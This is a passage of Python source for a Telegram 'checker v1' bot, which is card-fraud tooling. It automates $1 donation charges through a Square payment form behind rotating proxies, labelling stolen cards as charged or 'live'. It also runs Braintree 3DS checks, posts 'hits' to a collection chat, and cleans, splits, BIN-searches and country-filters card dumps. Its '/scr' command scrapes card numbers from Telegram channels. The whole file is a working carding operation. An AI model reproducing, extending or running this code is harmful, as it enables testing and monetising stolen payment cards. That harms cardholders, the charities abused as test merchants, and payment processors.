                         'button:has-text("Continue")'],
                        timeout_s=3.0,
                    )
                    await give_frame.wait_for_function(SQ_STEP3_COND, timeout=6_000, polling=100)
                    step3_ok = True
                except Exception:
                    pass
            if not step3_ok:
                result["message"] = "step3 not reached"
                result["elapsed"] = round(time.time() - t_start, 2)
                return result

            try:
                await give_frame.select_option('select[name="country"]', "US", timeout=3000)
            except Exception:
                pass
            try:
                await give_frame.wait_for_function("""() => {
                    const s = document.querySelector('select[name="state"]');
                    return s && s.options && s.options.length > 2;
                }""", timeout=3000, polling=100)
            except Exception:
                pass
            for sel, val in [('input[name="address1"]', address1),
                             ('input[name="address2"]', address2),
                             ('input[name="city"]', city),
                             ('input[name="zip"]', zip_code)]:
                await _sq_fill_fast(give_frame, sel, val)

            for sel in ['select[name="state"]', 'select[autocomplete="address-level1"]']:
                try:
                    s = give_frame.locator(sel).first
                    if await s.count() > 0:
                        await s.select_option(state, timeout=3000)
                        break
                except Exception:
                    pass

            for sel in ['input#square', 'label[for="square"]',
                        'label:has-text("Credit Card")',
                        'div:has-text("Donate with Credit Card")']:
                try:
                    loc = give_frame.locator(sel).first
                    if await loc.count() > 0:
                        await loc.click(timeout=2000, force=True)
                        break
                except Exception:
                    continue

            card_frame = await _sq_wait_child_frame(give_frame, "single-card", 8, poll_ms=120)
            if not card_frame:
                result["message"] = "card iframe not found"
                result["elapsed"] = round(time.time() - t_start, 2)
                return result

            async def type_card(selectors, value, delay=60, required=True):
                for sel in selectors:
                    try:
                        loc = card_frame.locator(sel).first
                        if await loc.count() == 0:
                            continue
                        await loc.click(timeout=1500, force=True)
                        await card_frame.wait_for_timeout(120)
                        await page.keyboard.press("Control+A")
                        await page.keyboard.press("Delete")
                        await card_frame.wait_for_timeout(80)
                        await page.keyboard.type(value, delay=delay)
                        await card_frame.wait_for_timeout(120)
                        await page.keyboard.press("Tab")
                        await card_frame.wait_for_timeout(350)
                        return True
                    except Exception:
                        continue
                return False

            await type_card(['#cardNumber', 'input[name="cardNumber"]'], cn)
            await type_card(['#expirationDate', 'input[name="expirationDate"]'], exp_str)
            await type_card(['#cvv', 'input[name="cvv"]'], cv)

            await type_card(
                ['#postalCode', 'input[name="postalCode"]', 'input[name="postal_code"]',
                 'input[autocomplete="postal-code"]', 'input[placeholder*="postal" i]',
                 'input[placeholder*="zip" i]', 'input[id*="postal" i]', 'input[id*="zip" i]'],
                zip_code, required=False)

            await page.wait_for_timeout(1000)

            submitted = await _sq_click_with_wait(
                give_frame,
                ['button[type="submit"]:has-text("Donate now")',
                 'button:has-text("Donate now")',
                 'button[type="submit"]'],
                timeout_s=5.0,
            )
            if not submitted:
                result["message"] = "submit failed"
                result["elapsed"] = round(time.time() - t_start, 2)
                return result

            deadline = time.time() + 30
            while time.time() < deadline:
                if response_data["checkout_response"]:
                    break
                await asyncio.sleep(0.2)

            if response_data["checkout_response"]:
                try:
                    j = json.loads(response_data["checkout_response"])
                    if j.get("type") == "redirect":
                        rurl = str(j.get("data", {}).get("redirectUrl", ""))
                        if "confirmation-receipt" in rurl:
                            rid = rurl.split("receipt-id=")[-1][:16] if "receipt-id=" in rurl else ""
                            result.update({"ok": True, "status": "CHARGE",
                                           "message": f"CHARGE 1.00$ (receipt: {rid})",
                                           "redirect_url": rurl})
                        else:
                            result.update({"ok": False, "status": "DECLINED",
                                           "message": f"redirect: {rurl[:100]}"})
                    else:
                        data = j.get("data", {})
                        errs = data.get("errors", {})
                        err_inner = errs.get("errors", {})
                        if err_inner:
                            for code, msgs in err_inner.items():
                                msg = msgs[0] if isinstance(msgs, list) and msgs else str(msgs)
                                im = re.search(r"'([A-Z_]+)'", msg)
                                ic = im.group(1) if im else code
                                ic_up = str(ic).upper()
                                msg_up = str(msg).upper()
                                if "INSUFFICIENT" in ic_up or "INSUFFICIENT_FUNDS" in msg_up:
                                    result.update({"ok": True, "status": "LIVE",
                                                   "message": "INSUFFICIENT_FUNDS",
                                                   "error_code": ic, "detail": msg})
                                else:
                                    result.update({"ok": False, "status": "DECLINED",
                                                   "message": ic, "error_code": ic, "detail": msg})
                                break
                        else:
                            result.update({"ok": False, "status": "DECLINED",
                                           "message": str(data)[:200] or "unknown"})
                except Exception as e:
                    result.update({"ok": False, "status": "DECLINED",
                                   "message": f"parse error: {e}"})
            else:
                result.update({"ok": False, "status": "DECLINED",
                               "message": "no response captured"})

            result["elapsed"] = round(time.time() - t_start, 2)
            return result
        finally:
            try: await browser.close()
            except Exception: pass


async def check_with_rotation(card_full):
    last = None
    for attempt in range(1, RETRY_ON_PROXY_FAIL + 1):
        pstr, p = _sq_get_next_proxy()
        try:
            res = await check_square_fast(card_full, proxy_dict=_sq_to_playwright_proxy(p))
            return res
        except ProxyFail as e:
            _sq_mark_proxy_dead(pstr)
            last = {"ok": False, "status": "ERROR", "message": f"proxy fail: {str(e)[:100]}",
                    "card": card_full, "elapsed": 0.0}
            continue
        except Exception as e:
            last = {"ok": False, "status": "ERROR",
                    "message": f"{type(e).__name__}: {str(e)[:100]}",
                    "card": card_full, "elapsed": 0.0}
            continue
    return last or {"ok": False, "status": "ERROR", "message": "all attempts failed",
                    "card": card_full, "elapsed": 0.0}


# ==================== Hit Sender ====================
async def send_hit(chat_id, hc, username, status_text, response, gateway_name):
    txt = f"""⚡ 𝗵𝗶𝘁 𝗗𝗲𝘁𝗲𝗰𝘁𝗲𝗱 #{hc} 📌
- - - - - - - - - - - - - - - - - - - - - -
⚡ 𝐔𝐬𝐞𝐫: @{username}
⚡ 𝐒𝐭𝐚𝐭𝐮𝐬: {status_text}
⚡ 𝐑𝐞𝐬𝐩𝐨𝐧𝐬𝐞: <code>{response}</code>
⚡ 𝐆𝐚𝐭𝐞𝐰𝐚𝐲: {gateway_name}
- - - - - - - - - - - - - - - - - - - - - -
🤖 checker v1"""
    try: await bot.send_message(HIT_CHAT_ID, premium_emoji(txt))
    except Exception: pass


# ==================== Formatters ====================
async def format_braintree_response(card_full, result_dict, taken, username, user_status, mode="Single"):
    bin_number = card_full.split("|")[0][:6]
    info, bank, country = await get_bin_info(bin_number)
    status = result_dict.get('status', 'ERROR')
    message = result_dict.get('message', '')
    mapping = {'authenticate_successful': ('Passed', '✅'),
               'authenticate_attempt_successful': ('Passed (Attempt)', '✅'),
               'challenge_required': ('OTP', '🔐'),
               'authenticate_frictionless_failed': ('Failed', '⚠️'),
               'authenticate_rejected': ('Not Enrolled', '⚠️'),
               'lookup_card_error': ('Not Enrolled', '⚠️')}
    if message in mapping: ds, se = mapping[message]
    elif status == 'ERROR': ds, se = 'Error', '❌'
    else: ds, se = message or 'Unknown', '❓'
    return premium_emoji(f"""💳 #brantree_3ds [{mode}]
- - - - - - - - - - - - - - - - - - - - - -
📋 𝗖𝗖 : <code>{card_full}</code>
📌 𝗥𝗲𝘀𝗽𝗼𝗻𝘀𝗲 : <code>{message}</code>
{se} 𝗦𝘁𝗮𝘁𝘂𝘀 : {ds}
⏱ 𝗧𝗶𝗺𝗲 : <code>{taken}s</code>
- - - - - - - - - - - - - - - - - - - - - -
📊 𝗜𝗻𝗳𝗼 : <code>{info}</code>
🏦 𝗕𝗮𝗻𝗸 : <code>{bank}</code>
🌐 𝗖𝗼𝘂𝗻𝘁𝗿𝘆 : <code>{country}</code>
👤 𝗥𝗲𝗾 𝗕𝘆 : @{username} ({user_status})
- - - - - - - - - - - - - - - - - - - - - -
🤖 checker v1""")


async def format_square_response(card_full, result, taken, username, user_status, mode="Single"):
    bin_number = card_full.split("|")[0][:6]
    info, bank, country = await get_bin_info(bin_number)
    status = result.get("status", "ERROR")
    message = result.get("message", "")
    if status == "CHARGE": se, st = "🔥", "Charge $1"
    elif status == "LIVE": se, st = "💵", "Live (Insufficient)"
    elif status == "DECLINED": se, st = "❌", "Declined"
    else: se, st = "⚠️", "Error"
    return premium_emoji(f"""💳 #Square_1$ [{mode}]
- - - - - - - - - - - - - - - - - - - - - -
📋 𝗖𝗖 : <code>{card_full}</code>
📌 𝗥𝗲𝘀𝗽𝗼𝗻𝘀𝗲 : <code>{message}</code>
{se} 𝗦𝘁𝗮𝘁𝘂𝘀 : {st}
⏱ 𝗧𝗶𝗺𝗲 : <code>{taken}s</code>
- - - - - - - - - - - - - - - - - - - - - -
📊 𝗜𝗻𝗳𝗼 : <code>{info}</code>
🏦 𝗕𝗮𝗻𝗸 : <code>{bank}</code>
🌐 𝗖𝗼𝘂𝗻𝘁𝗿𝘆 : <code>{country}</code>
👤 𝗥𝗲𝗾 𝗕𝘆 : @{username} ({user_status})
- - - - - - - - - - - - - - - - - - - - - -
🤖 checker v1""")


# ==================== Square File Processor ====================
async def process_square_file(file_path, chat_id, gateway_name="Square 1$", username="Unknown"):
    global hit_counter
    if not HAS_PLAYWRIGHT:
        await bot.send_message(chat_id, premium_emoji("❌ Playwright not installed on the server."))
        return
    user_id = chat_id
    stop_users[user_id] = False
    try:
        charge = live = declined = errors = 0
        counter = 0
        with open(file_path, 'r', encoding='utf-8', errors='ignore') as f:
            lines = f.readlines()
        valid_cards = []
        for line in lines:
            valid_cards.extend(extract_cards_from_text(line))
        total = len(valid_cards)
        if total == 0:
            await bot.send_message(chat_id, premium_emoji("❌ No valid cards found."))
            return
        panel_resp = await send_raw(chat_id, premium_emoji("🧪 Square 1$ Checking..."))
        panel_msg_id = panel_resp.get("result", {}).get("message_id")
        us = get_user_status(user_id)
        for card_full in valid_cards:
            if stop_users.get(user_id):
                await bot.send_message(chat_id, premium_emoji("🛑 Stopped."))
                return
            counter += 1
            t0 = time.time()
            result = await check_with_rotation(card_full)
            taken = round(time.time() - t0, 2)
            status = result.get("status", "ERROR")
            msg = result.get("message", "")
            if status == "CHARGE":
                charge += 1
                text = await format_square_response(card_full, result, taken, username, us, "Mass")
                m = await bot.send_message(chat_id, text)
                try: await bot.pin_chat_message(chat_id, m.message_id, disable_notification=True)
                except Exception: pass
                hit_counter += 1
                await send_hit(chat_id, hit_counter, username, "🔥 Charge $1", msg, gateway_name)
            elif status == "LIVE":
                live += 1
                text = await format_square_response(card_full, result, taken, username, us, "Mass")
                await bot.send_message(chat_id, text)
                hit_counter += 1
                await send_hit(chat_id, hit_counter, username, "💵 Live (Insufficient)", msg, gateway_name)
            elif status == "DECLINED":
                declined += 1
            else:
                errors += 1
            stop_rows = [[{"text": "STOP", "callback_data": f"stop_mass_{user_id}",
                           "style": "danger", "icon_custom_emoji_id": BUTTON_EMOJI["stop"]}]]
            panel = f"""⚡ {gateway_name}
⏱ 𝐓𝐢𝐦𝐞: <code>{taken}s</code>
⚡ 𝐑𝐞𝐬𝐮𝐥𝐭: <code>{msg[:80]}</code>
- - - - - - - - - - - - - - - -
🔥 𝐂𝐡𝐚𝐫𝐠𝐞: <code>{charge}</code>
💵 𝐋𝐢𝐯𝐞: <code>{live}</code>
❌ 𝐃𝐞𝐜𝐥𝐢𝐧𝐞𝐝: <code>{declined}</code>
⚠️ 𝐄𝐫𝐫𝐨𝐫: <code>{errors}</code>
- - - - - - - - - - - - - - - -
💳 𝐂𝐚𝐫𝐝: <code>{card_full}</code>
- - - - - - - - - - - - - - - -
📊 𝐓𝐨𝐭𝐚𝐥: <code>{counter}/{total}</code>"""
            if panel_msg_id:
                try:
                    await edit_raw(chat_id, panel_msg_id, premium_emoji(panel), rows=stop_rows)
                except Exception:
                    pass
            await asyncio.sleep(1)
        await bot.send_message(chat_id, premium_emoji(f"🚀 {gateway_name} complete!\n📊 Total: {counter} | 🔥 {charge} | 💵 {live} | ❌ {declined} | ⚠️ {errors}"))
    except Exception as e:
        await bot.send_message(chat_id, premium_emoji(f"❌ Error: {e}"))


# ==================== Tools ====================
async def _download_doc(message: Message):
    os.makedirs("downloads", exist_ok=True)
    fi = await bot.get_file(message.document.file_id)
    fp = f"downloads/{message.document.file_id}.txt"
    await bot.download(file=fi.file_id, destination=fp)
    return fp


@dp.message(Command("clean"))
async def clean_command(message: Message):
    if banned_guard(message): return
    if not message.reply_to_message or not message.reply_to_message.document:
        await reply_raw(message, premium_emoji("💡 Reply to a file with /clean")); return
    msg = await bot.reply_to(message, premium_emoji("🧹 Cleaning..."))
    try:
        fp = await _download_doc(message.reply_to_message)
        with open(fp, 'r', encoding='utf-8', errors='ignore') as f:
            lines = f.readlines()
        total = len(lines)
        valid = []
        seen = set()
        removed = 0
        for line in lines:
            found = extract_cards_from_text(line)
            if not found: removed += 1; continue
            for c in found:
                if is_expired(c): removed += 1; continue
                if c in seen: removed += 1; continue
                seen.add(c); valid.append(c)
        pct = (len(valid) / total * 100) if total else 0
        text = f"""🧹 𝐂𝐥𝐞𝐚𝐧 𝐂𝐨𝐦𝐩𝐥𝐞𝐭𝐞!
- - - - - - - - - - - - - - - -
📊 𝐓𝐨𝐭𝐚𝐥: <code>{total}</code>
✅ 𝐊𝐞𝐩𝐭: <code>{len(valid)}</code>
❌ 𝐑𝐞𝐦𝐨𝐯𝐞𝐝: <code>{removed}</code>
📈 𝐏𝐫𝐢𝐯𝐚𝐭𝐞 %: <code>{pct:.1f}%</code>
- - - - - - - - - - - - - - - -
🤖 checker v1"""
        await bot.edit_message_text(premium_emoji(text), chat_id=message.chat.id, message_id=msg.message_id)
        if valid:
            data = ("\n".join(valid) + "\n").encode()
            await bot.send_document(message.chat.id,
                BufferedInputFile(data, filename=f"cleaned_{len(valid)}.txt"),
                caption=premium_emoji(f"✅ Cleaned ({len(valid)})"))
        try: os.remove(fp)
        except Exception: pass
    except Exception as e:
        await bot.edit_message_text(premium_emoji(f"❌ Error: {e}"), chat_id=message.chat.id, message_id=msg.message_id)


@dp.message(Command("split"))
async def split_command(message: Message):
    if banned_guard(message): return
    if not message.reply_to_message or not message.reply_to_message.document:
        await reply_raw(message, premium_emoji("💡 Reply to a file with /split [number]")); return
    args = message.text.split()[1:]
    if not args:
        await reply_raw(message, premium_emoji("💡 Usage: <code>/split [parts]</code>")); return
    try:
        np = int(args[0])
        if np < 2:
            await reply_raw(message, premium_emoji("❌ Minimum parts is 2")); return
    except Exception:
        await reply_raw(message, premium_emoji("❌ Invalid number")); return
    msg = await bot.reply_to(message, premium_emoji("📁 Splitting..."))
    try:
        fp = await _download_doc(message.reply_to_message)
        with open(fp, 'r', encoding='utf-8', errors='ignore') as f:
            lines = f.readlines()
        cards = []
        for line in lines:
            cards.extend(extract_cards_from_text(line))
        total = len(cards)
        if total == 0:
            await bot.edit_message_text(premium_emoji("❌ No valid cards."), chat_id=message.chat.id, message_id=msg.message_id)
            try: os.remove(fp)
            except Exception: pass
            return
        per = total // np
        if per < SPLIT_MIN_PER_PART:
            mx = max(2, total // SPLIT_MIN_PER_PART)
            await bot.edit_message_text(premium_emoji(f"❌ Cannot split into {np} parts.\n\n📊 Total: <code>{total}</code>\n📉 Min/part: <code>{SPLIT_MIN_PER_PART}</code>\n✅ Max parts: <code>{mx}</code>"), chat_id=message.chat.id, message_id=msg.message_id)
            try: os.remove(fp)
            except Exception: pass
            return
        username = message.from_user.username or message.from_user.first_name or "Unknown"
        text = f"""📁 𝐏𝐚𝐫𝐭𝐬 𝐂𝐨𝐦𝐩𝐥𝐞𝐭𝐞!
- - - - - - - - - - - - - - - -
⚡ 𝐏𝐚𝐫𝐭𝐬: <code>{np}</code>
⚡ 𝐏𝐞𝐫 𝐏𝐚𝐫𝐭: <code>{per}</code>
⚡ 𝐓𝐨𝐭𝐚𝐥: <code>{total}</code>
- - - - - - - - - - - - - - - -
⚡ 𝐁𝐲: @{username}
- - - - - - - - - - - - - - - -
🤖 checker v1"""
        await bot.edit_message_text(premium_emoji(text), chat_id=message.chat.id, message_id=msg.message_id)
        for i in range(np):
            s = i * per
            e = s + per if i < np - 1 else total
            part = cards[s:e]
            data = ("\n".join(part) + "\n").encode()
            await bot.send_document(message.chat.id,
                BufferedInputFile(data, filename=f"part_{i+1}.txt"),
                caption=premium_emoji(f"📁 Part {i+1}/{np} - {len(part)} cards"))
        os.remove(fp)
    except Exception as e:
        await bot.edit_message_text(premium_emoji(f"❌ Error: {e}"), chat_id=message.chat.id, message_id=msg.message_id)


@dp.message(Command("bin"))
async def bin_search(message: Message):
    if banned_guard(message): return
    args = message.text.split()[1:]
    if not args:
        await reply_raw(message, premium_emoji("💡 Usage: <code>/bin 531260</code>")); return
    prefix = args[0].strip()
    if len(prefix) < 6 or not prefix.isdigit():
        await reply_raw(message, premium_emoji("❌ Prefix must be at least 6 digits")); return
    msg = await bot.reply_to(message, premium_emoji(f"🔍 Searching <code>{prefix}</code>..."))
    try:
        found = []
        for sd in ["downloads", "."]:
            if not os.path.exists(sd): continue
            for fn in os.listdir(sd):
                if not fn.endswith('.txt'): continue
                try:
                    with open(os.path.join(sd, fn), 'r', encoding='utf-8', errors='ignore') as f:
                        for line in f:
                            for c in extract_cards_from_text(line):
                                if c.startswith(prefix): found.append(c)
                except Exception: continue
        found = list(set(found))
        if not found:
            await bot.edit_message_text(premium_emoji(f"❌ No cards starting with <code>{prefix}</code>"), chat_id=message.chat.id, message_id=msg.message_id)
            return
        text = f"""🔍 𝐁𝐈𝐍 𝐒𝐞𝐚𝐫𝐜𝐡
- - - - - - - - - - - - - - - -
🔢 𝐏𝐫𝐞𝐟𝐢𝐱: <code>{prefix}</code>
📊 𝐅𝐨𝐮𝐧𝐝: <code>{len(found)}</code>
- - - - - - - - - - - - - - - -
🤖 checker v1"""
        await bot.edit_message_text(premium_emoji(text), chat_id=message.chat.id, message_id=msg.message_id)
        data = ("\n".join(found) + "\n").encode()
        await bot.send_document(message.chat.id,
            BufferedInputFile(data, filename=f"bin_{prefix}.txt"),
            caption=premium_emoji(f"📁 {len(found)} cards"))
    except Exception as e:
        await bot.edit_message_text(premium_emoji(f"❌ Error: {e}"), chat_id=message.chat.id, message_id=msg.message_id)


# ==================== /fl ====================
FL_STORAGE = {}

def _cards_from_file(fp):
    if not os.path.exists(fp): return []
    seen = set()
    with open(fp, 'r', encoding='utf-8', errors='ignore') as f:
        for line in f:
            for c in extract_cards_from_text(line):
                if c in seen: continue
                seen.add(c)
    return list(seen)


async def _resolve_countries(cards):
    out = {}
    bin_cache = {}
    for c in cards:
        b = c[:6]
        if b not in bin_cache:
            try: bin_cache[b] = await get_country_code(b)
            except Exception: bin_cache[b] = "Unknown"
        country = bin_cache[b] or "Unknown"
        out.setdefault(country, []).append(c)
    return out


@dp.message(Command("fl"))
async def fl_command(message: Message):
    if banned_guard(message): return
    args = message.text.split()[1:]
    if args:
        target = args[0].strip().upper()
        if not message.reply_to_message or not message.reply_to_message.document:
            await reply_raw(message, premium_emoji("💡 Reply to a file with <code>/fl US</code>")); return
        msg = await bot.reply_to(message, premium_emoji(f"🌐 Filtering for <code>{target}</code>..."))
        try:
            fp = await _download_doc(message.reply_to_message)
            cards = _cards_from_file(fp)
            out = await _resolve_countries(cards)
            tc = []
            for cn, cs in out.items():
                if cn.upper() == target or target in cn.upper(): tc.extend(cs)
            if not tc:
                await bot.edit_message_text(premium_emoji(f"❌ No cards for <code>{target}</code>"), chat_id=message.chat.id, message_id=msg.message_id)
                try: os.remove(fp)
                except Exception: pass
                return
            await bot.edit_message_text(premium_emoji(f"✅ Found <code>{len(tc)}</code> cards for <code>{target}</code>"), chat_id=message.chat.id, message_id=msg.message_id)
            data = ("\n".join(tc) + "\n").encode()
            await bot.send_document(message.chat.id,
                BufferedInputFile(data, filename=f"fl_{target}.txt"),
                caption=premium_emoji(f"🌐 {target} — {len(tc)} cards"))
            try: os.remove(fp)
            except Exception: pass
        except Exception as e:
            await bot.edit_message_text(premium_emoji(f"❌ Error: {e}"), chat_id=message.chat.id, message_id=msg.message_id)
        return
    if not message.reply_to_message or not message.reply_to_message.document:
        await reply_raw(message, premium_emoji("💡 Reply to a file with <code>/fl</code> or <code>/fl US</code>")); return
    msg = await bot.reply_to(message, premium_emoji("🌐 Analyzing countries..."))
    try:
        fp = await _download_doc(message.reply_to_message)
        cards = _cards_from_file(fp)
        if not cards:
            await bot.edit_message_text(premium_emoji("❌ No valid cards."), chat_id=message.chat.id, message_id=msg.message_id)
            try: os.remove(fp)
            except Exception: pass
            return
        out = await _resolve_countries(cards)
        sk = f"{message.from_user.id}_{int(time.time())}"
        FL_STORAGE[sk] = {"fp": fp, "country_map": out, "chat_id": message.chat.id}
        sc = sorted(out.items(), key=lambda kv: len(kv[1]), reverse=True)
        lines = ["🌐 <b>Countries found:</b>", ""]
        for cn, cs in sc: lines.append(f"• <b>{cn}</b> — <code>{len(cs)}</code>")
        lines.append("")
        lines.append("👇 Tap a country to filter:")
        buttons = []
        for cn, cs in sc[:40]:
            if not cn or cn.lower() == "unknown": continue
            buttons.append({"text": f"{cn} ({len(cs)})", "callback_data": f"fl_pick_{sk}_{cn}"[:64]})
        rows = [buttons[i:i+2] for i in range(0, len(buttons), 2)]
        await edit_raw(message.chat.id, msg.message_id, premium_emoji("\n".join(lines)), rows=rows)
    except Exception as e:
        await bot.edit_message_text(premium_emoji(f"❌ Error: {e}"), chat_id=message.chat.id, message_id=msg.message_id)


@dp.callback_query(F.data.startswith("fl_pick_"))
async def fl_pick_callback(call: CallbackQuery):
    await answer_raw(call)
    try:
        parts = call.data.split("_", 3)
        sk = parts[2]
        cn = parts[3] if len(parts) > 3 else ""
        entry = FL_STORAGE.get(sk)
        if not entry:
            await answer_raw(call, "Expired. Run /fl again.", show_alert=True)
            return
        ccards = None
        for c, cs in entry["country_map"].items():
            if c.upper() == cn.upper(): ccards = cs; break
        if not ccards:
            await answer_raw(call, "No cards for this country.", show_alert=True)
            return
        data = ("\n".join(ccards) + "\n").encode()
        await bot.send_document(entry["chat_id"],
            BufferedInputFile(data, filename=f"fl_{cn}.txt"),
            caption=premium_emoji(f"🌐 <b>{cn}</b> — <code>{len(ccards)}</code> cards"))
    except Exception as e:
        try: await answer_raw(call, f"Error: {e}", show_alert=True)
        except Exception: pass


# ==================== /scr ====================
async def _resolve_channel(link):
    link = link.strip()
    if "t.me/+" in link or "joinchat" in link:
        m = re.search(r'(?:t\.me/\+|joinchat/)([A-Za-z0-9_-]+)', link)
        if not m: return None, "Invalid invite link", None, False, False
        ih = m.group(1)
        try:
            info = await tg_client(CheckChatInviteRequest(ih))
            if isinstance(info, tl_types.ChatInviteAlready): return info.chat, None, ih, False, False
            if isinstance(info, tl_types.ChatInvitePeek): return info.chat, None, ih, False, False
            if isinstance(info, tl_types.ChatInvite): return None, None, ih, True, False
        except FloodWaitError as e: return None, f"FloodWait: {e.seconds}s", ih, False, False
        except Exception as e: return None, f"Invite check failed: {e}", ih, False, False
        return None, None, ih, True, False
    m = re.match(r'https?://t\.me/([A-Za-z0-9_]{4,})', link) or re.match(r'@?([A-Za-z0-9_]{4,})', link)
    if not m: return None, "Invalid link", None, False, False
    un = m.group(1)
    try:
        e = await tg_client.get_entity(un)
        return e, None, None, False, False
    except ChannelPrivateError: return None, "private", None, False, False
    except UsernameNotOccupiedError: return None, "not_found", None, False, False
    except UsernameInvalidError: return None, "invalid_username", None, False, False
    except Exception as e:
        s = str(e).lower()
        if "stars" in s or "premium" in s: return None, "stars_required", None, False, True
        return None, f"resolve_error: {e}", None, False, False


async def _join_channel(link, ih):
    if ih:
        try:
            await tg_client(ImportChatInviteRequest(ih))
            return True, None, False
        except InviteRequestSentError: return False, "join_request_sent", False
        except FloodWaitError as e: return False, f"floodwait_{e.seconds}", False
        except Exception as e:
            s = str(e).lower()
            if "stars" in s or "payment" in s: return False, "stars_required", True
            return False, f"join_failed: {e}", False
    try:
        e = await tg_client.get_entity(link)
        await tg_client(JoinChannelRequest(e))
        return True, None, False
    except InviteRequestSentError: return False, "join_request_sent", False
    except Exception as e:
        s = str(e).lower()
        if "stars" in s or "payment" in s: return False, "stars_required", True
        return False, f"join_failed: {e}", False


async def scrape_channel(link, amount, user_id):
    if not tg_client:
        return {"error": "Telethon not configured. Use /set_session first."}
    limit = get_scr_limit(user_id)
    if amount > limit:
        return {"error": f"Limit exceeded. Your max is {limit} per call."}
    t_start = time.time()
    entity, err, ih, needs_join, is_stars = await _resolve_channel(link)
    if err == "private": return {"error": "Channel is private and you're not a member."}
    if err == "not_found": return {"error": "Channel/Group not found."}
    if err == "invalid_username": return {"error": "Invalid username."}
    if err == "stars_required" or is_stars: return {"error": "stars_required", "stars": True, "link": link}
    if err and not needs_join: return {"error": err}
    if needs_join:
        joined, jerr, sflag = await _join_channel(link, ih)
        if sflag: return {"error": "stars_required", "stars": True, "link": link}
        if jerr == "join_request_sent": return {"error": "join_request_sent"}
        if jerr and jerr.startswith("floodwait"): return {"error": jerr}
        if not joined and jerr: return {"error": jerr}
        entity, err, _, _, _ = await _resolve_channel(link)
        if not entity: return {"error": f"Joined but cannot resolve: {err}"}
    if not entity: return {"error": "Cannot resolve entity."}
    cards = set()
    removed = 0
    scanned = 0
    async for msg in tg_client.iter_messages(entity, limit=None):
        scanned += 1
        if not msg or not msg.message: continue
        for c in extract_cards_from_text(msg.message):
            if len(cards) >= amount: break
            if is_expired(c): removed += 1; continue
            cards.add(c)
        if len(cards) >= amount: break
        if scanned > amount * 50 + 5000: break
    return {"cards": list(cards), "found": len(cards), "removed": removed,
            "scanned": scanned, "time": round(time.time() - t_start, 2), "amount": amount}


@dp.message(Command("scr"))
async def scr_command(message: Message):
    if banned_guard(message): return
    args = message.text.split()[1:]
    if len(args) < 2:
        await reply_raw(message, premium_emoji("💡 Usage: <code>/scr [link] [amount]</code>")); return
    link = args[0].strip()
    try:
        amount = int(args[1])
        if amount <= 0: raise ValueError
    except Exception:
        await reply_raw(message, premium_emoji("❌ Invalid amount.")); return
    user_id = message.from_user.id
    limit = get_scr_limit(user_id)
    if amount > limit:
        await reply_raw(message, premium_emoji(f"❌ Max {limit} for your tier.")); return
    if not tg_client:
        await reply_raw(message, premium_emoji("❌ Telethon not configured. Ask admin to use /set_session.")); return
    msg = await bot.reply_to(message, premium_emoji(f"📥 Scraping <code>{link}</code> for {amount} cards..."))
    try:
        res = await scrape_channel(link, amount, user_id)
        if res.get("error") == "stars_required":
            await bot.edit_message_text(premium_emoji(f"⭐ <b>Channel requires Telegram Stars.</b>\n\n🔗 {link}\n\nPay for the channel, then re-run /scr."), chat_id=message.chat.id, message_id=msg.message_id)
            return
        if res.get("error") == "join_request_sent":
            await bot.edit_message_text(premium_emoji(f"⏳ <b>Join request sent.</b>\n\nWait for admin approval on <code>{link}</code>."), chat_id=message.chat.id, message_id=msg.message_id)
            return
        if res.get("error"):
            await bot.edit_message_text(premium_emoji(f"❌ {res['error']}"), chat_id=message.chat.id, message_id=msg.message_id); return
        cards = res["cards"]; found = res["found"]; removed = res["removed"]
        taken = res["time"]; amt = res["amount"]
        un = message.from_user.username or message.from_user.first_name or "Unknown"
        if found == 0:
            await bot.edit_message_text(premium_emoji("❌ No cards extracted."), chat_id=message.chat.id, message_id=msg.message_id); return
        cond = f"\n• 𝐂𝐨𝐧𝐝𝐢𝐭𝐢𝐨𝐧: channel only had <code>{found}</code>" if found < amt else ""
        text = f"""📥 𝐒𝐜𝐫𝐚𝐩𝐞 𝐑𝐞𝐬𝐮𝐥𝐭
- - - - - - - - - - - - - - - -
🔗 𝐋𝐢𝐧𝐤: <code>{link}</code>
🎯 𝐀𝐦𝐨𝐮𝐧𝐭: <code>{amt}</code>
✅ 𝐅𝐨𝐮𝐧𝐝: <code>{found}</code>
🗑 𝐑𝐞𝐦𝐨𝐯𝐞𝐝: <code>{removed}</code>{cond}
⏱ 𝐓𝐢𝐦𝐞: <code>{taken}s</code>
👤 𝐑𝐞𝐪 𝐁𝐲: @{un}
- - - - - - - - - - - - - - - -
🤖 checker v1"""
        await bot.edit_message_text(premium_emoji(text), chat_id=message.chat.id, message_id=msg.message_id)
        data = ("\n".join(cards) + "\n").encode()
        await bot.send_document(message.chat.id,
            BufferedInputFile(data, filename=f"scr_{found}.txt"),
            caption=premium_emoji(f"📥 {found} cards extracted"))
    except Exception as e:
        await bot.edit_message_text(premium_emoji(f"❌ Error: {e}"), chat_id=message.chat.id, message_id=msg.message_id)


# ==================== Helper: resolve user id/username ====================
async def resolve_target_user(message, arg):
    arg = arg.strip()
    if arg.isdigit():
        return int(arg), None
    if tg_client:
        try:
            uname = arg.lstrip("@")
            ent = await tg_client.get_entity(uname)
            return ent.id, None
        except Exception as e:
            return None, str(e)
    return None, "Telethon not configured; use numeric ID only."


# ==================== /vbv & /sq ====================
@dp.message(Command("vbv"))
async def vbv_check(message: Message):
    if banned_guard(message): return
    uid = message.from_user.id
    ALL_USERS.add(uid)
    if uid not in ADMINS and (uid not in VIP_USERS or VIP_USERS[uid] < time.time()):
        now = time.time()
        if now - last_check_time.get(uid, 0) < ANTI_SPAM_SECONDS:
            await reply_raw(message, premium_emoji(f"⏳ Wait {ANTI_SPAM_SECONDS}s.")); return
        last_check_time[uid] = now
    args = message.text.split()[1:]
    if not args:
        await reply_raw(message, premium_emoji("💡 Usage: <code>/vbv [card]</code>")); return
    card = " ".join(args)
    msg = await bot.reply_to(message, premium_emoji("💳 Checking Braintree 3DS..."))
    t0 = time.time()
    loop = asyncio.get_event_loop()
    rd = await loop.run_in_executor(None, bt_checker.check_card, card)
    taken = round(time.time() - t0, 2)
    un = message.from_user.username or message.from_user.first_name or "Unknown"
    us = get_user_status(uid)
    text = await format_braintree_response(card, rd, taken, un, us, "Single")
    try: await bot.edit_message_text(text, chat_id=message.chat.id, message_id=msg.message_id)
    except Exception: pass


@dp.message(Command("sq"))
async def sq_check(message: Message):
    if banned_guard(message): return
    global hit_counter
    uid = message.from_user.id
    ALL_USERS.add(uid)
    if uid not in ADMINS and (uid not in VIP_USERS or VIP_USERS[uid] < time.time()):
        now = time.time()
        if now - last_check_time.get(uid, 0) < ANTI_SPAM_SECONDS:
